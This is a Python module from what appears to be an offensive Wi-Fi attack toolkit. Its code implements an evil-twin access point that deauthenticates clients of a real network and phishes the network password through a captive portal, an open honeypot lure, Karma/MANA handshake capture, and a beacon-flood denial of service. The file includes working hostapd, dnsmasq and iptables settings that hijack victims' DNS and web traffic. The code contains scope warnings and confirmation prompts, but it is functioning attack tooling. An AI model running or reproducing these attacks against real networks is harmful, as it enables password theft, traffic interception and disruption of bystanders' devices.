"""Rogue-infrastructure modules: Evil Twin, Honeypot, Karma, Beacon flood.

These create look-alike / rogue access points and need AP mode on the adapter.
The captive portal is a GENERIC, unbranded Wi-Fi-password/login demo — it
imitates no real company and collects no payment details. Everything is torn
down (hostapd/dnsmasq/iptables/IP) on exit.
"""
import os
import time
import shutil

from . import ui, config
from .system import run
from .attacks import _popen, _kill, _targeted_deauth
from .portal import PortalServer


def _hw_mode(channel):
    try:
        return "a" if int(channel) > 14 else "g"
    except (TypeError, ValueError):
        return "g"


def _resolve_ap_iface(wm, args, mon, steer_target, times):
    """Return an AP-capable interface, switching the single card if needed."""
    ap_iface = args.ap_interface
    single_card = not ap_iface
    if single_card:
        if steer_target:
            ui.warn("single adapter: pre-deauthing the real AP, then switching this "
                    "card to AP mode (use --ap-interface for simultaneous deauth)")
            _targeted_deauth(mon, steer_target.bssid, steer_target.clients,
                             times["deauth_count"])
        run(["airmon-ng", "stop", mon], timeout=20)
        ap_iface = wm.base_iface
        run(["ip", "link", "set", ap_iface, "up"])
    return ap_iface, single_card


def _serve_rogue_ap(wm, args, times, ssid, channel, steer_target=None,
                    kind="eviltwin"):
    """Core rogue-AP engine: hostapd + dnsmasq + iptables + captive portal."""
    for tool in ("hostapd", "dnsmasq"):
        if shutil.which(tool) is None:
            ui.bad(f"{tool} not installed — {kind} unavailable (run install.sh)")
            return {"type": kind, "captured": False}

    mon = wm.mon_iface
    ap_iface, single_card = _resolve_ap_iface(wm, args, mon, steer_target, times)
    gw = "10.0.0.1"
    os.makedirs(config.WORK_DIR, exist_ok=True)
    hconf = config.WORK_DIR / "hostapd.conf"
    dconf = config.WORK_DIR / "dnsmasq.conf"
    hconf.write_text(
        f"interface={ap_iface}\ndriver=nl80211\nssid={ssid}\n"
        f"hw_mode={_hw_mode(channel)}\nchannel={channel}\n"
        "auth_algs=1\nignore_broadcast_ssid=0\n")
    dconf.write_text(
        f"interface={ap_iface}\nbind-interfaces\n"
        "dhcp-range=10.0.0.10,10.0.0.250,255.255.255.0,12h\n"
        f"dhcp-option=3,{gw}\ndhcp-option=6,{gw}\n"
        f"address=/#/{gw}\nno-resolv\nlog-queries\n")

    ui.action(f"launching {kind} '{ui.paint(ssid, ui.C.cyan)}' on ch {channel} "
              f"via {ap_iface}")
    run(["ip", "addr", "flush", "dev", ap_iface])
    run(["ip", "addr", "add", f"{gw}/24", "dev", ap_iface])

    hostapd_p, hlog = _popen(["hostapd", str(hconf)], "hostapd.log")
    time.sleep(3)
    if hostapd_p.poll() is not None:
        ui.bad("hostapd failed to start (adapter may not support AP mode) — see "
               f"{config.WORK_DIR/'hostapd.log'}")
        hlog.close()
        return {"type": kind, "captured": False}
    dnsmasq_p, dlog = _popen(["dnsmasq", "-C", str(dconf), "-d"], "dnsmasq.log")
    run(["iptables", "-t", "nat", "-A", "PREROUTING", "-i", ap_iface,
         "-p", "tcp", "--dport", "80", "-j", "DNAT", "--to-destination", f"{gw}:80"])

    portal = PortalServer(ssid, host=gw, port=80)
    try:
        portal.start()
    except OSError as e:
        ui.bad(f"could not bind captive portal on {gw}:80 ({e})")

    ui.good(f"{kind} live — broadcasting '{ssid}', captive portal serving")
    ui.info(f"waiting for a client to join + submit (Ctrl-C to stop) · "
            f"log: {config.LOOT_DIR/'portal_creds.log'}")

    result = {"type": kind, "captured": False}
    limit = times.get("eviltwin_time", 600) if kind == "eviltwin" \
        else times.get("karma_time", 600)
    try:
        deadline = time.time() + max(limit, 60)
        with ui.Spinner(f"{kind} running — clients can join") as sp:
            while time.time() < deadline:
                time.sleep(2)
                if portal.captured:
                    c = portal.captured[-1]
                    result = {"type": kind, "captured": True,
                              "key": c["psk"], "client": c["ip"]}
                    ui.good(f"credential submitted by {c['ip']}: "
                            f"{ui.paint(c['psk'], ui.C.green)}")
                    break
                sp.set_label(f"{kind} running — {_client_count(ap_iface)} client(s)")
    except KeyboardInterrupt:
        ui.warn(f"{kind} stopped by user")
    finally:
        portal.stop()
        _kill(dnsmasq_p); _kill(hostapd_p); dlog.close(); hlog.close()
        run(["iptables", "-t", "nat", "-D", "PREROUTING", "-i", ap_iface,
             "-p", "tcp", "--dport", "80", "-j", "DNAT",
             "--to-destination", f"{gw}:80"])
        run(["ip", "addr", "flush", "dev", ap_iface])
        if single_card:
            ui.info("adapter left in managed/AP mode; re-run Detro to scan again")
    return result


def evil_twin(wm, target, args, times):
    """Clone the target SSID as an open twin, steer clients over, phish the PSK."""
    ssid = target.essid or "FreeWiFi"
    return _serve_rogue_ap(wm, args, times, ssid, target.channel or "6",
                           steer_target=target, kind="eviltwin")


def honeypot(wm, args, times):
    """Open 'free Wi-Fi' lure with a chosen SSID (no target, no deauth)."""
    ssid = getattr(args, "honeypot_ssid", None) or ui.prompt(
        "honeypot SSID to broadcast", default="Free WiFi") or "Free WiFi"
    ui.warn("a honeypot lures ANY nearby device that joins — confirm every device "
            "that might connect is in your authorized scope.")
    if not ui.confirm(f"broadcast open honeypot '{ssid}'?", default=False):
        return {"type": "honeypot", "captured": False}
    return _serve_rogue_ap(wm, args, times, ssid, "6", steer_target=None,
                           kind="honeypot")


def _client_count(ap_iface):
    rc, out, _ = run(["iw", "dev", ap_iface, "station", "dump"])
    return out.count("Station")


def karma(wm, args, times):
    """Respond to any probed SSID (requires hostapd-mana)."""
    mana = shutil.which("hostapd-mana")
    if not mana:
        ui.bad("hostapd-mana not installed — Karma/MANA unavailable.")
        ui.info("install sensepost/hostapd-mana to enable this module.")
        return {"type": "karma", "captured": False}
    ui.warn("Karma lures ANY device probing for a saved network — very broad. "
            "Confirm every nearby device is in your authorized scope.")
    if not ui.confirm("proceed with Karma/MANA?", default=False):
        return {"type": "karma", "captured": False}
    ap_iface = args.ap_interface or wm.base_iface
    conf = config.WORK_DIR / "mana.conf"
    conf.write_text(
        f"interface={ap_iface}\ndriver=nl80211\nssid=Internet\n"
        "channel=6\nhw_mode=g\nmana_wpaout=/tmp/detro-work/mana.hccapx\n"
        "enable_mana=1\nmana_loud=1\n")
    ui.action("starting hostapd-mana (loud karma mode)")
    p, log = _popen([mana, str(conf)], "mana.log")
    try:
        with ui.Spinner("karma AP up — luring probing clients (Ctrl-C to stop)"):
            time.sleep(max(times.get("karma_time", 300), 30))
    except KeyboardInterrupt:
        ui.warn("karma stopped by user")
    finally:
        _kill(p); log.close()
    return {"type": "karma", "captured": False}


def beacon_flood(mon, args, ssid_file=None):
    """Flood fake beacons — mdk4 if present, else a scapy fallback."""
    if not ui.confirm("beacon flood spams fake SSIDs to every scanner in range "
                      "(nuisance DoS). proceed?", default=False):
        return {"type": "beacon", "captured": False}
    tool = shutil.which("mdk4") or shutil.which("mdk3")
    if tool:
        cmd = [tool, mon, "b", "-s", "100"]
        cmd += (["-f", ssid_file] if ssid_file and os.path.isfile(ssid_file)
                else ["-c", "6"])
        ui.action(f"beacon flood via {os.path.basename(tool)} (Ctrl-C to stop)")
        p, log = _popen(cmd, "beacon.log")
        try:
            with ui.Spinner("flooding fake beacons"):
                while p.poll() is None:
                    time.sleep(1)
        except KeyboardInterrupt:
            ui.warn("beacon flood stopped by user")
        finally:
            _kill(p); log.close()
        return {"type": "beacon", "captured": False}
    # scapy fallback
    from . import rf
    return rf.beacon_flood(mon)
